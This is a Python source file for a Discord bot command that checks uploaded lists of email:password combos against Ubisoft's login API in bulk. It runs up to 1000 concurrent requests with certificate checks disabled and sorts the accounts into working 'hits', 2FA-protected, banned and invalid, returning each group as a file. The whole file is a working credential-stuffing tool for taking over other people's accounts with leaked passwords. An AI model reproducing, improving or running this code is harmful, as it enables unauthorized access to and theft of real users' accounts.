"""
checker_cog.py — Discord /check command
Attach a .txt file of email:pass combos, get results back as .txt files.

Add to your bot: await bot.load_extension("checker_cog")
"""

import asyncio
import base64
import io
import time
import random
from collections import defaultdict

import aiohttp
import discord
from discord import app_commands
from discord.ext import commands

import utils

UBI_APP_ID     = "74e71609-1ddf-47da-9073-71ac3aa8c90c"
UBI_SESSION_ID = "54d7c839-db2c-45dd-b93c-f3a8b6985197"
UBI_SESSIONS   = "https://public-ubiservices.ubi.com/v3/profiles/sessions"
UA             = "UbiServices_SDK_2019.Release.27_PC32_anDream"

MAX_COMBOS_PER_CHECK = 10_000  # max per single /check call
DEFAULT_THREADS      = 300

def _headers(auth: str) -> dict:
    return {
        "Content-Type"              : "application/json",
        "Ubi-AppId"                 : UBI_APP_ID,
        "Ubi-SessionId"             : UBI_SESSION_ID,
        "Authorization"             : auth,
        "User-Agent"                : UA,
        "Ubi-RequestedPlatformType" : "uplay",
    }

async def _check_one(session: aiohttp.ClientSession, email: str, password: str) -> tuple[str, str]:
    """Returns (category, result_line)."""
    token = base64.b64encode(f"{email}:{password}".encode()).decode()
    try:
        async with session.post(
            UBI_SESSIONS,
            headers=_headers(f"Basic {token}"),
            json={},
            ssl=False,
            timeout=aiohttp.ClientTimeout(total=15),
        ) as r:
            status = r.status
            data   = await r.json(content_type=None)

        twofa  = data.get("twoFactorAuthenticationTicket")
        ticket = data.get("ticket")
        pid    = data.get("profileId") or data.get("userId")
        msg    = data.get("message", "").lower()
        code   = data.get("errorCode", 0)

        if ticket:
            return "VALID_NFA", f"{email}:{password} | UID:{pid}"
        if twofa:
            return "VALID_2FA", f"{email}:{password}"
        if status == 401:
            if "banned" in msg or code in (2008, 2009):
                return "BANNED", f"{email}:{password}"
            return "INVALID", f"{email}:{password}"
        if status == 403:
            if "banned" in msg:
                return "BANNED", f"{email}:{password}"
            return "INACCESSIBLE", f"{email}:{password}"
        if status == 429:
            return "INACCESSIBLE", f"{email}:{password}"
        return "INACCESSIBLE", f"{email}:{password}"

    except asyncio.TimeoutError:
        return "INACCESSIBLE", f"{email}:{password}"
    except Exception as e:
        return "ERRORS", f"{email}:{password} | {str(e)[:60]}"


async def run_check(combos: list, threads: int = DEFAULT_THREADS) -> dict:
    """Run bulk check. Returns dict of category -> list of result lines."""
    results    = defaultdict(list)
    semaphore  = asyncio.Semaphore(threads)
    lock       = asyncio.Lock()

    connector = aiohttp.TCPConnector(limit=threads + 50, ssl=False)

    async def bounded_check(session, email, password):
        async with semaphore:
            cat, line = await _check_one(session, email, password)
            async with lock:
                results[cat].append(line)

    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [bounded_check(session, e, p) for e, p in combos]
        await asyncio.gather(*tasks)

    return dict(results)


class Checker(commands.Cog):
    def __init__(self, bot):
        self.bot      = bot
        self.running  = {}  # user_id -> True (prevent double runs)

    @app_commands.command(name="check", description="Bulk check Ubisoft accounts from a .txt file.")
    @app_commands.describe(
        file="Upload a .txt file with email:pass combos (one per line)",
        threads="Concurrent threads (default 300, max 1000)"
    )
    async def check(self, interaction: discord.Interaction,
                    file: discord.Attachment,
                    threads: int = DEFAULT_THREADS):

        if not await utils.owner_only(interaction): return

        if interaction.user.id in self.running:
            return await interaction.response.send_message(
                "❌ You already have a check running. Wait for it to finish.", ephemeral=True)

        if not file.filename.endswith(".txt"):
            return await interaction.response.send_message("❌ Please upload a .txt file.", ephemeral=True)

        threads = max(1, min(threads, 1000))

        await interaction.response.defer(ephemeral=True)

        # Download file
        try:
            raw = await file.read()
            text = raw.decode("utf-8", errors="ignore")
        except Exception as e:
            return await interaction.followup.send(f"❌ Could not read file: `{e}`", ephemeral=True)

        # Parse combos
        combos = []
        for line in text.splitlines():
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = line.split(":", 1)
            if len(parts) == 2:
                combos.append((parts[0].strip(), parts[1].strip()))

        if not combos:
            return await interaction.followup.send("❌ No valid `email:pass` combos found.", ephemeral=True)

        if len(combos) > MAX_COMBOS_PER_CHECK:
            return await interaction.followup.send(
                f"❌ Max {MAX_COMBOS_PER_CHECK:,} combos per check. Your file has {len(combos):,}.\n"
                f"Split it into smaller files or use the standalone checker.py for bulk runs.",
                ephemeral=True)

        self.running[interaction.user.id] = True

        # Progress message
        start = time.time()
        progress_msg = await interaction.followup.send(
            embed=discord.Embed(
                title="🔄 Checking...",
                description=f"**{len(combos):,}** combos · **{threads}** threads\nThis may take a few minutes...",
                color=0x5865F2),
            ephemeral=True, wait=True)

        try:
            results = await run_check(combos, threads)
        except Exception as e:
            self.running.pop(interaction.user.id, None)
            return await progress_msg.edit(
                embed=discord.Embed(title="❌ Check failed", description=f"`{e}`", color=0xFF0000))

        self.running.pop(interaction.user.id, None)

        elapsed = int(time.time() - start)
        m, s    = divmod(elapsed, 60)

        # Build summary embed
        total   = len(combos)
        nfa     = len(results.get("VALID_NFA", []))
        twofa   = len(results.get("VALID_2FA", []))
        invalid = len(results.get("INVALID", []))
        banned  = len(results.get("BANNED", []))
        inac    = len(results.get("INACCESSIBLE", []))
        errors  = len(results.get("ERRORS", []))

        embed = discord.Embed(
            title="✅ Check Complete",
            color=0x57F287 if nfa > 0 else 0x5865F2
        )
        embed.add_field(name="📊 Total Checked", value=f"`{total:,}`", inline=True)
        embed.add_field(name="⏱ Time",           value=f"`{m}m {s}s`", inline=True)
        embed.add_field(name="⚡ CPM",            value=f"`{int(total / max(elapsed,1) * 60):,}`", inline=True)
        embed.add_field(name="✅ Valid NFA",      value=f"`{nfa:,}`",     inline=True)
        embed.add_field(name="🔐 Valid 2FA",      value=f"`{twofa:,}`",   inline=True)
        embed.add_field(name="❌ Invalid",        value=f"`{invalid:,}`", inline=True)
        embed.add_field(name="🚫 Banned",         value=f"`{banned:,}`",  inline=True)
        embed.add_field(name="⚠️ Inaccessible",  value=f"`{inac:,}`",    inline=True)
        embed.add_field(name="💥 Errors",         value=f"`{errors:,}`",  inline=True)

        # Build output files
        files = []
        CATS = {
            "VALID_NFA"     : "✅ Hits (NFA)",
            "VALID_2FA"     : "🔐 Valid 2FA",
            "BANNED"        : "🚫 Banned",
            "INVALID"       : "❌ Invalid",
            "INACCESSIBLE"  : "⚠️ Inaccessible",
            "ERRORS"        : "💥 Errors",
        }
        for cat, label in CATS.items():
            lines = results.get(cat, [])
            if lines:
                content = "\n".join(lines).encode("utf-8")
                files.append(discord.File(io.BytesIO(content), filename=f"{cat}.txt"))

        await progress_msg.edit(embed=embed)

        if files:
            await interaction.followup.send(
                content=f"📁 **Result files** ({len(files)} categories with results):",
                files=files,
                ephemeral=True
            )
        else:
            await interaction.followup.send("No results to send.", ephemeral=True)


async def setup(bot):
    await bot.add_cog(Checker(bot))
